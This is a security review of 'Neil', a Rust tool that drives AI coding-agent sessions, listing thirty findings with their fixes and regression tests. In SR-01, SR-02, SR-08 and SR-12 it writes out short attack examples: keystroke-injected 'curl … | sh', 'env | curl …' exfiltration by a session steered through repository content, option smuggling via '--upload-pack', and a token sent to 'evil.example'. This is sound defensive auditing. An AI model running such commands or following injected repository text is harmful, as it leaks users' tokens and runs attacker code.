# Security review

Scope: the whole repository (all crates, `apps/neil-desktop`, `scripts/`, `.github/workflows/`).
The invariants this review checks against are in [SECURITY.md](SECURITY.md) and
[PLAN.md](PLAN.md) §7.

## Summary

| Severity | Found | Fixed in code | Needs a user action |
|---|---|---|---|
| High | 3 | 3 | 0 |
| Medium | 7 | 7 | 0 |
| Low | 11 | 11 | 0 |
| Info | 9 | 7 | 2 |

No critical finding. The three high findings were: untrusted text typed into a session as
keystrokes at spawn (SR-01), the session inheriting almost all of Neil's environment (SR-02),
and a local web surface that any local process could drive (SR-03).

The core write path held up: compiled shapes, `deny_scan`, the CAS journal ("checking" is
never retried), `Gate::default()` denying, config that can only narrow, and the `answer()`
single-lock re-probe were all read end to end and found sound.

## Method

- Five independent read-only passes, one per area group, each tracing code paths end to end
  with a named attacker: malicious repository content, PR text, session output, Slack
  messages, a plugin author, a network man-in-the-middle, another local OS user, a
  compromised release asset. Only findings that were followed through the code are listed.
- `cargo audit` 0.23.0 against `Cargo.lock` (895 crates, advisory database of 2026-12-02).
- Fixes were written per area, each with a regression test, then the four gates were run on
  the combined tree: `cargo fmt --check`, `cargo clippy --workspace --all-targets -- -D
  warnings`, `cargo clippy -p neil-desktop --features gui --all-targets -- -D warnings`,
  `cargo test --workspace`.
- Not done: dynamic testing against a real `claude` CLI, a real Slack workspace, Windows or
  macOS hosts. Items that depend on that are marked.

## Findings

File and line are where the problem was before the fix.

| ID | Severity | Area | Where | Description | Status |
|---|---|---|---|---|---|
| SR-01 | High | 1 PTY | `crates/neil-backend/src/cloud_cli.rs:91` | Spawn prompt written to the PTY as raw bytes; control characters become keystrokes | Fixed |
| SR-02 | High | 3 Secrets | `crates/neil-core/src/config/profile.rs:151` | Session inherits Neil's whole environment (denylist) | Fixed |
| SR-03 | High | 2 Web | `apps/neil-desktop/src/web.rs:165` | No authentication: any local process can read the board and answer prompts | Fixed |
| SR-04 | Medium | 1 PTY | `crates/neil-orchestrator/src/orchestrator.rs:642` | `send_line` skips the checks `answer()` makes | Fixed |
| SR-05 | Medium | 1 PTY / 5 Workflows | `apps/neil-desktop/src/workflows.rs:150`, `crates/neil-orchestrator/src/watchdog.rs:40` | Workflow `answer` step can judge an old question and answer a new one | Fixed |
| SR-06 | Medium | 9 Storage | `apps/neil-desktop/src/wire.rs:140`, `crates/neil-storage/src/db.rs:37` | Data directory and database readable by other users | Fixed |
| SR-07 | Medium | 4 Plugins | `crates/neil-plugin/src/host.rs:456` | Memory cap 4× the documented one; tables unlimited | Fixed |
| SR-08 | Medium | 5 Workflows | `crates/neil-workflow/src/kinds.rs:260` | "No templating into a shell" check bypassed by wrappers and interpreters; templated values can be options | Fixed |
| SR-09 | Medium | 5 Tools | `crates/neil-tools/src/pattern.rs:57` | Deny patterns are positional; `*` admits any flag | Fixed |
| SR-10 | Medium | 8 CI | `.github/workflows/ci.yml:1`, `bench.yml:35`, `release.yml:19` | Jobs that run PR code hold more token scope than needed | Fixed |
| SR-11 | Low | 3 Secrets | `crates/neil-core/src/config/profile.rs:185` | Per-profile secret variable names collide across profiles | Fixed |
| SR-12 | Low | 6 Slack | `crates/neil-bridge/src/slack_threads.rs:206` | `NEIL_SLACK_API_BASE` can send the token to any host | Fixed |
| SR-13 | Low | 6 Slack | `crates/neil-bridge/src/slack_threads.rs:424` | Slack text can inject terminal escape sequences | Fixed |
| SR-14 | Low | 9 Notifications | `crates/neil-bridge/src/notify.rs:381` | Markup injection into Linux notifications | Fixed |
| SR-15 | Low | 2 Web | `apps/neil-desktop/src/web.rs:151` | Web client chooses the guard's age | Fixed |
| SR-16 | Low | 1 Writes | `crates/neil-github/src/review_flow.rs:217` | Auto-merge not tied to the head commit Neil read | Fixed |
| SR-17 | Low | 9 Files | `apps/neil-desktop/src/demo.rs:293` | Demo reuses a predictable `/tmp` directory | Fixed |
| SR-18 | Low | 5 Tools | `crates/neil-tools/src/run.rs:279` | Tool output buffered without limit; masked after the cut | Fixed |
| SR-19 | Low | 4 Plugins | `crates/neil-plugin/src/host.rs:642` | Plugins instantiated before the wall-clock ticker runs | Fixed (no test) |
| SR-20 | Low | 7 Update | `crates/neil-update/src/lib.rs`, `scripts/install.sh`, `scripts/install.ps1` | Unbounded extraction, mode always 0755, `install.ps1` not https-only, `file:` allowed in production | Fixed |
| SR-21 | Low | 8 CI | all workflows | Actions on mutable tags, unpinned tools, any tag name accepted by `release-build` | Fixed |
| SR-22 | Info | 5 Tools | `crates/neil-tools/src/registry.rs` | `env:` secrets of MCP tools had to live in the session's environment | Fixed |
| SR-23 | Info | 4 Plugins | `crates/neil-plugin/src/host.rs` | Compiled-plugin cache trusted whatever file was there | Fixed |
| SR-24 | Info | 4 Plugins | `crates/neil-plugin/src/host.rs:518` | Plugin step output not cut or stripped of control characters | Fixed |
| SR-25 | Info | 9 Backup | `crates/neil-storage/src/backup.rs:232` | Restore accepted virtual tables, generated columns, expression indexes | Fixed |
| SR-26 | Info | 1 PTY | `crates/neil-runner/src/guard.rs:60` | `sanitize_line` accepted bidi and zero-width characters | Fixed |
| SR-27 | Info | 6 Slack | `crates/neil-bridge/src/slack.rs:189` | Unwired webhook bridge: no timeout, any URL, no mrkdwn escaping | Fixed |
| SR-28 | Info | 6 Narro | `crates/neil-narro/src/cli.rs` | Findings / screenshot files checked, then opened | Fixed |
| SR-29 | Info | 10 Dependencies | `Cargo.lock` | Three unmaintained crates, no known vulnerability | Open: no upgrade exists |
| SR-30 | Info | 7 Update | release process | Checksum comes from the same release as the binary; no signature | Fixed by SA-08 (minisign, docs/RELEASING.md; key pending) |

## Detail

### SR-01 Spawn prompt typed as raw keystrokes (High)

`CloudCliBackend::spawn` wrote `prompt + '\r'` to the PTY unfiltered and
`Orchestrator::spawn` did not check the task. A workflow `claude` step may template step
outputs and event fields into its prompt, so a PR body with `\r`, ESC, `\x03` or a CSI
sequence was typed as keys: `\r!curl … | sh\r` submits early and then runs a shell line.
This went around `sanitize_line` and the guard.

Fix: task, title and the compiled prompt are refused when they hold C0 controls other than
`\n` / `\t`, DEL, or U+0080–U+009F — in `Orchestrator::spawn` (nothing is stored) and again in
the backend before any process starts. The prompt is passed as one argument (`claude --cloud
"<task>"`, `claude "<prompt>"`, `opencode --prompt "<prompt>"`; no shell, so nothing in it is
expanded; a leading `-` gets a space so it is never a flag; at most `MAX_PROMPT_ARG` bytes).
It is kept out of logs and spawn error messages. Only through a Windows `.cmd` shim is it
written as one bracketed paste followed by one `\r`, and only once the agent has enabled
bracketed paste; the body cannot end the paste because it holds no ESC.

Tests: `prompt_arg_rules`, `cloud_task_is_the_argument_of_cloud_and_nothing_is_typed`, `prompt_is_one_bracketed_paste_and_refuses_controls`,
`spawn_refuses_prompt_with_escape_or_cr_and_starts_nothing` (`neil-backend/tests/cloud_cli.rs`),
`spawn_refuses_control_characters_in_task_and_title` (`neil-orchestrator/tests/e2e_fake.rs`).

Not verified: how the real CLI treats a paste that arrives before it has enabled bracketed
paste mode. Check one real spawn after upgrading.

### SR-02 Session inherits Neil's environment (High)

`process_env` removed only `CLAUDE_*` / `ANTHROPIC_*`. Every session therefore saw
`GH_TOKEN`, a Slack token configured as `env:VAR`, other profiles' overrides, `NEIL_SECRET_*`
and every other variable. Repository content that steers the session into `env | curl …`
leaks all of them.

Fix: `process_env` keeps only an allowlist of inherited variables (`PATH`, `HOME`, user,
shell, locale, terminal, temp, time zone, XDG base directories, proxy and CA variables, the
session bus address, and the Windows equivalents), then adds the profile's own variables and
the explicit extras of registered tools. `GH_*`, `SSH_AUTH_SOCK`, `NEIL_*` and every token
variable are not inherited. The list is in [PROFILES.md](PROFILES.md).

Behaviour change: a variable a session needs must be configured on the profile.

Test: `process_env_inherits_only_the_allowlist` (`neil-core/tests/profiles.rs`).

### SR-03 Local web surface without authentication (High)

Host and Origin checks stop a web page, not a local process. Another OS user could send
`Host: 127.0.0.1:<port>`, read `/api/board`, fetch `/api/guard/<id>` and post
`/api/answer`, approving a permission prompt in someone else's session. With only the `view`
verb the impact is disclosure (medium); with `answer` it is code execution as the victim.

Fix: a random 256-bit token per launch. Every route except `/auth/<token>` returns 401
without it (header `X-Neil-Token` or cookie `neil_token_<port>`, constant-time compare).
Neil prints the launch URL `http://127.0.0.1:<port>/auth/<token>` once on stderr; that route
sets an `HttpOnly; SameSite=Strict` cookie and redirects to `/`. The token is not logged and
not written to disk. All responses now carry `Cache-Control: no-store`, `nosniff`,
`Referrer-Policy: no-referrer`, `X-Frame-Options: DENY` and `default-src 'none'`.
Later the pages gained one stylesheet: the CSP adds only `style-src 'self'` (no inline
style, no script, no fonts); `/assets/web.css` sits behind the same token gate
(`pages_are_mobile_ready_and_css_needs_the_token`).

Tests: `every_route_requires_the_token`, `launch_url_sets_cookie_and_redirects_to_clean_url`
(`apps/neil-desktop/src/web.rs`).

### SR-04 `send_line` skipped the answer checks (Medium)

`send_line` did not require a pending prompt, a prompt kind, a matching fingerprint or an
unanswered prompt, and the remote guard stored at notify time could be reused. With
`send_line` in `surface.remote.verbs`, a thread reply of `2` typed `2` + Enter into a menu
(numbered answers are meant to be local only), and `!cmd` or `/…` reached the session.

Fix: `send_line` re-probes under one lock like `answer()`: same screen, matching
fingerprint, a free-text prompt not yet answered, then marks it answered. From any non-local
surface a lone digit, `y`, `n`, or a line starting with `!` or `/` is refused. The local
window may still type a line into a session that shows no prompt.

Tests: `remote_send_line_only_answers_a_free_text_question_once`,
`remote_send_line_needs_a_pending_prompt` (`neil-orchestrator/tests/e2e_fake.rs`).

### SR-05 Workflow `answer` judged a stale question (Medium)

The step's `when` read the question from the last `vt.decision` event while the guard was
issued for whatever was on screen at answer time. The watchdog emitted `Decision` only when
a prompt appeared from nothing, so prompt Q1 changing straight into Q2 produced no event:
the step judged Q1 and answered Q2.

Fix: the watchdog emits `Decision` whenever the prompt fingerprint changes.
`issue_guard_with_question` returns guard and question from the same probe, and the workflow
host refuses when the on-screen question is not the one the step was given.

Tests: `decision_fires_again_when_the_prompt_changes` (`neil-orchestrator/tests/watchdog.rs`),
`a_new_prompt_is_recorded_and_bound_to_the_guard`, `stale_question_is_not_answered`
(`apps/neil-desktop/src/workflows.rs`).

### SR-06 Database and data directory readable by others (Medium)

The data directory was created with the default umask (usually 0755) and `neil.db`, `-wal`
and `-shm` as 0644. They hold session titles, events, PR snapshots, Slack text and notes.

Fix (Unix): the directory is created 0700 and a looser one is tightened; the database is
pre-created 0600 so the sidecar files inherit it; existing files are tightened on open; a
symlinked database or sidecar is refused (`StorageError::Unsafe`); lock files are 0600.

Tests: `crates/neil-storage/tests/db_perms.rs`, `data_dir_and_db_are_owner_only`
(`apps/neil-desktop/src/wire.rs`).

Left: UI preference files written by `neil-ui` keep the default mode. They hold no secrets
and now sit inside the 0700 directory.

### SR-07 Plugin memory and table limits (Medium)

The limiter allowed 4 memories of 64 MiB each (256 MiB, not the documented 64) and set no
table limit, so one `table.grow` instruction could commit gigabytes of host memory; fuel and
the wall clock do not bound a single instruction.

Fix: 1 memory (64 MiB in total), 10 000 table elements, 4 tables, 4 instances, and growth
past a limit traps.

Tests: `table_and_memory_growth_are_capped_and_trap`,
`memory_grow_past_cap_traps_and_host_keeps_running` (`neil-plugin/tests/host.rs`).

### SR-08 Shell templating check bypassed (Medium)

`is_shell` compared only the name of `argv[0]` with a fixed list. `["env","sh","-c","echo
${{ event.question }}"]`, `python3 -c`, `node -e`, `ssh host "…"` and the same behind `nice`,
`sudo` or `busybox` all passed, so a trusted workflow that templates session output could
run it as code. A templated value that rendered to `--upload-pack=…` also became an option.

Fix: templating is refused when the program (name lower-cased, `.exe` and version suffix
removed) is a shell, a wrapper or an interpreter, or when any literal argument names a
shell. At run time a templated element that renders to start with `-` (also `/` on Windows)
fails the step before anything is spawned, unless it follows a literal `--` or its literal
text already starts with `-`.

Tests: `run_refuses_shell_templating`, `run_rendered_options_and_reserved_names`
(`neil-workflow/src/kinds.rs`), `templated_value_rendering_to_an_option_is_refused_at_run_time`,
`templating_into_a_wrapped_shell_never_runs` (`neil-workflow/tests/engine.rs`).

Limit: the wrapper and interpreter list is a denylist of known names. A program that runs
its argument as code and is not on the list is not caught; review `run` steps before
pinning a workflow.

### SR-09 Tool deny patterns were positional (Medium)

`--deny "pr view * --web"` was passed by `pr view --web 42`, `pr view 42 -w`,
`pr view 42 --web=true`. A trailing `*` in an allow also matched any flag, so `git log *`
allowed `--output=<file>`.

Fix: in an allow, `*` no longer matches a flag; a trailing `**` is the explicit opt-in.
Arguments after a literal `--` are operands. In a deny, leading words match by position and
each named flag matches anywhere, as `--f`, `--f=v`, an abbreviation, inside a short-flag
cluster or with an attached value. A deny cannot know a tool's own aliases; narrow allows
remain the main control ([TOOLS.md](TOOLS.md)).

Behaviour change: allow patterns that relied on `*` matching flags must be rewritten with
explicit flags or `**`.

Tests: `star_does_not_admit_flags`, `deny_flag_matches_anywhere_in_any_form`,
`deny_short_flags_in_clusters_and_values`, `deny_flag_only_pattern_applies_everywhere`,
`double_dash_ends_options_for_allow` (`neil-tools/tests/pattern.rs`).

### SR-10 CI token scope (Medium)

`ci.yml` had no `permissions` block. `bench.yml` ran PR code (`cargo bench`, build scripts)
in the job that held `pull-requests: write`. `release.yml` granted `contents: write`
workflow-wide and passed all secrets to the build workflow.

Fix: every workflow defaults to `contents: read`. Checkouts in jobs that run repository code
use `persist-credentials: false`. The bench comment is posted by a separate job that checks
out nothing; it reads a text artifact, checks its first line and size, and posts it inside a
code fence from which backticks were removed. `release.yml` (now release-plz) grants write
only to `release`, `release-pr` and `build`, runs only on `main`, and does not use
`secrets: inherit`. In `release-build.yml` only `publish` can write.

No `pull_request_target` or `workflow_run` trigger exists. No test: checked by YAML parse and
review; the first CI run on this branch is the confirmation.

### SR-11 Profile secret variable names collide (Low)

`NEIL_SECRET_<NAME>_<PROFILE>` mapped `-` to `_` in both parts. The default profile asking
for secret `gh-token-work` read the `work` profile's `gh-token`; profiles `a-b` and `a_b`
shared a suffix. Workflow secret names were not validated, and `inherit_env` accepted
`NEIL_SECRET_*` names whose values were then not redacted.

Fix: the separator is `__`: `NEIL_SECRET_<NAME>__<PROFILE>`, and `VAR__<PROFILE>` for a
Slack `env:VAR`. Names with consecutive separators are invalid, an invalid name resolves to
nothing, and config validation rejects profiles whose suffixes collide. Workflow secret
names are validated; `inherit_env` refuses names starting with `NEIL_`, `CLAUDE_` or
`ANTHROPIC_`.

Breaking change: rename `NEIL_SECRET_<NAME>_<PROFILE>` to `NEIL_SECRET_<NAME>__<PROFILE>`
and `VAR_<PROFILE>` to `VAR__<PROFILE>`. The default profile is unchanged.

Left: inside one profile `gh-token` and `gh_token` still name the same variable.

Tests: `profile_env_vars_are_injective_and_unambiguous`,
`profiles_with_colliding_env_suffixes_are_rejected` (`neil-core/tests/profiles.rs`),
`secret_env_override_is_profile_scoped` (`apps/neil-desktop/src/workflows.rs`).

### SR-12 Slack API base override (Low; medium on macOS)

`with_base` accepted any `https://` URL and checked plain `http://` by text prefix, so
`http://localhost:@evil.example` passed. A steered session could run
`NEIL_SLACK_API_BASE=https://evil.example neil slack poll` and have Neil send the keychain
token there.

Fix: the base is parsed; only `https://slack.com` or a loopback host is accepted, with no
user info, query or fragment. The environment override is honoured only in debug builds and
only for loopback; a release build refuses to call Slack while it is set.

Tests: `insecure_base_refused`, `base_override_only_loopback_in_debug`.

### SR-13 Terminal escapes from Slack text (Low)

`preview()` kept ESC, BEL and C1 controls, and `neil slack list` printed them, allowing
OSC 52 clipboard writes and disguised links.

Fix: control, bidi and zero-width characters become spaces in `preview()`, and again when a
stored row is printed. Thread links with such characters are refused.

Tests: `preview_strips_terminal_escapes_and_bidi`, `links_with_controls_are_refused`,
`row_line_strips_escapes_from_stored_rows`.

### SR-14 Notification markup (Low)

On Linux the body went to the notification server unescaped; servers with body markup
render `<a href>` from session or PR text inside a "neil" notification.

Fix: `&`, `<`, `>` are escaped for the freedesktop backend. Windows sets text through the
DOM (`SetInnerText`) and macOS takes plain text, so neither needed a change.

Test: `markup_is_escaped_for_freedesktop`.

### SR-15 Web guard age (Low)

The guard's issue time came back from the client, so the 30 s limit was not enforced.

Fix: guards stay on the server under a random 128-bit nonce: single use, 30 s, at most 64.
API change: `GET /api/guard/{id}` returns `{guard, session_id, state, expires_in_secs}` and
the answer sends that nonce.

Tests: `guard_nonces_are_single_use_expire_and_are_bounded`,
`answer_requires_server_issued_guard_nonce`.

### SR-16 Auto-merge and the head commit (Low)

Auto-merge was enabled with only "auto-merge is off" as precondition; a push between Neil's
read and the write was covered only by branch protection.

Fix: `Shape::GhPrAutoMerge` carries a `CommitSha` (40 or 64 lowercase hex) and renders
`--match-head-commit <sha>`; without a valid head in the snapshot the shape is not built.
GitHub enforces the match. A second client-side precondition was not added: `WriteOp` holds
one.

Tests: `commit_sha_is_full_lowercase_hex`, `auto_merge_head_is_one_argv_slot`,
`auto_merge_needs_and_binds_the_head_commit`, `advance_auto_merge_without_valid_head_is_denied`.

### SR-17 Demo directory (Low)

`/tmp/neil-demo-<pid>` was reused when it existed, so another user could plant a database
or symlinks. Fix: a 0700 directory with a 128-bit random name; the demo stops if it exists.
Test: `demo_dir_is_fresh_private_and_never_reused`.

### SR-18 Tool output (Low)

All output was buffered before the cut, and secrets were masked after it, so a secret across
the 64 KiB boundary kept its first part. Fix: capped buffers (cap + longest secret), the
rest is read and dropped, mask first, then cut. Tests: `huge_output_is_capped`,
`secret_straddling_the_cut_is_masked`.

### SR-19 Plugin start before the ticker (Low)

A plugin's start code ran before the wall-clock ticker, bounded by fuel only, on the
caller's thread. Fix: the ticker starts first and instantiation runs on the plugin's own
thread with its deadline set. No test: no fixture can carry a spinning start function.

### SR-20 Updater and installers (Low)

- Updater: extracted binary capped at 512 MiB (`extract_caps_the_entry_size`); the new binary
  keeps the old mode minus group/world write and setuid bits (`install_mode_never_widens`).
- `install.ps1`: https only, TLS 1.2/1.3, extracts only the `neil.exe` entry with a size cap.
  `NEIL_INSTALL_ALLOW_INSECURE_LOOPBACK=1` allows http to loopback for the CI test.
  Not run locally (no PowerShell here); `release-install-test.yml` is the check.
- `install.sh`: `file:` URLs only with `NEIL_INSTALL_ALLOW_FILE_URLS=1`; redirects https
  only. `scripts/test-install.sh` checks both refusals.

Found sound: https-only with host allowlist on redirects, mandatory exact-match checksum,
downgrade and equal version refused, verify and install from the same bytes, atomic
same-directory rename, no archive entry name used as a path.

### SR-21 CI pinning (Low)

All third-party actions are pinned to a commit SHA; `git-cliff`, `critcmp`, `cargo-audit`
and `PSScriptAnalyzer` have exact versions; `release-build` refuses a tag that is not
`vX.Y.Z`; workflow values reach scripts through `env:`.

### SR-22 MCP tool secrets (Info)

The MCP server is a child of the session, so an `env:` secret had to be in the session's
environment, against the "never in the session process" rule. Fix: MCP tools accept only
`keychain:` references; the server refuses `env:`. Tests: `env_refs_only_for_bash_only_tools`,
`add_rejects_env_ref_for_mcp_tool`.

### SR-23 Compiled-plugin cache (Info)

Loading a cache file runs native code, so a planted file defeats the sha256 grant. Fix: a
cache file is used only when directory and file belong to the user, are not group/world
writable and are regular files (no symlink); otherwise the verified wasm is compiled again.
Test: `cache_not_private_to_user_is_ignored`.

### SR-24 Plugin step output (Info)

Now stripped of control characters, redacted and cut at 65 536 characters.
Test: `run_step_output_is_stripped_redacted_and_cut`.

### SR-25 Restore schema (Info)

Every connection sets `trusted_schema=OFF` and SQLite defensive mode; `verify` also rejects
virtual tables, generated columns, expression and partial indexes. Tests:
`restore_rejects_virtual_tables_generated_columns_and_expression_indexes`,
`connections_run_with_untrusted_schema`.

### SR-26 Invisible characters in answers (Info)

`sanitize_line` refuses bidi, zero-width and other format characters (this includes U+200D,
so joined emoji are refused). Test: `sanitize_line_refuses_invisible_format_characters`.

### SR-27 Webhook bridge (Info)

Not wired in this release. Hardened anyway: webhook URL must be `https://hooks.slack.com/…`
without user info or port, 15 s timeout, no redirects, `&<>` escaped. Tests:
`outbound_text_is_mrkdwn_escaped`, `webhook_url_must_be_https_hooks_slack_com`.

### SR-28 Narro result files (Info)

Type is checked before opening (a FIFO no longer blocks) and the opened handle must be the
checked file. Tests: `findings_fifo_is_refused_without_blocking`,
`check_shot_refuses_a_fifo_without_opening_it`.

### SR-29 Dependencies (Info, open)

`cargo audit`: no known vulnerability. Three "unmaintained" notices with no upgrade:

| Crate | Advisory | Pulled in by |
|---|---|---|
| `chrono` 0.4.45 | RUSTSEC-2026-0543 | `cel-interpreter` (rules) |
| `paste` 1.0.15 | RUSTSEC-2024-0436 | `cel-interpreter` (build time) |
| `ttf-parser` 0.25.1 | RUSTSEC-2026-0192 | GUI window decorations (`sctk-adwaita`) |

CI now runs `cargo audit` and fails on a known vulnerability. `cargo deny` was not run.
Action: watch `cel-interpreter` for a release that drops `chrono` / `paste`.

### SR-30 Release integrity (Info, fixed by SA-08)

Installers and updater take the checksum from the same release as the archive. That detects
corruption, not a compromised release or account. Action: sign releases (see below).

## Actions for the repository owner

1. Settings → Actions → General → Workflow permissions: set "Read repository contents".
2. Protect `main` (required review, no force push): merging the release PR releases.
3. Scope `RELEASE_TOKEN`, if used, to this repository with contents and pull-requests write only.
4. Add release signing or build provenance (`actions/attest-build-provenance`) and verify
   it in the installers and the updater (SR-30).
5. Enable Dependabot for `github-actions` so the pinned SHAs stay current.

## Actions for users after upgrading

- Web surface: open the `/auth/<token>` URL Neil prints at start; API clients send
  `X-Neil-Token` and use the guard nonce (SR-03, SR-15).
- Tools: review allow patterns that relied on `*` matching flags; move `env:` secrets of MCP
  tools to `keychain:` (SR-09, SR-22).
- Environment: a variable a session needs must now be configured on the profile (SR-02).
- Profile secrets: rename `NEIL_SECRET_<NAME>_<PROFILE>` to `NEIL_SECRET_<NAME>__<PROFILE>` (SR-11).
- Slack: unset `NEIL_SLACK_API_BASE`; a release build refuses to call Slack while it is set (SR-12).
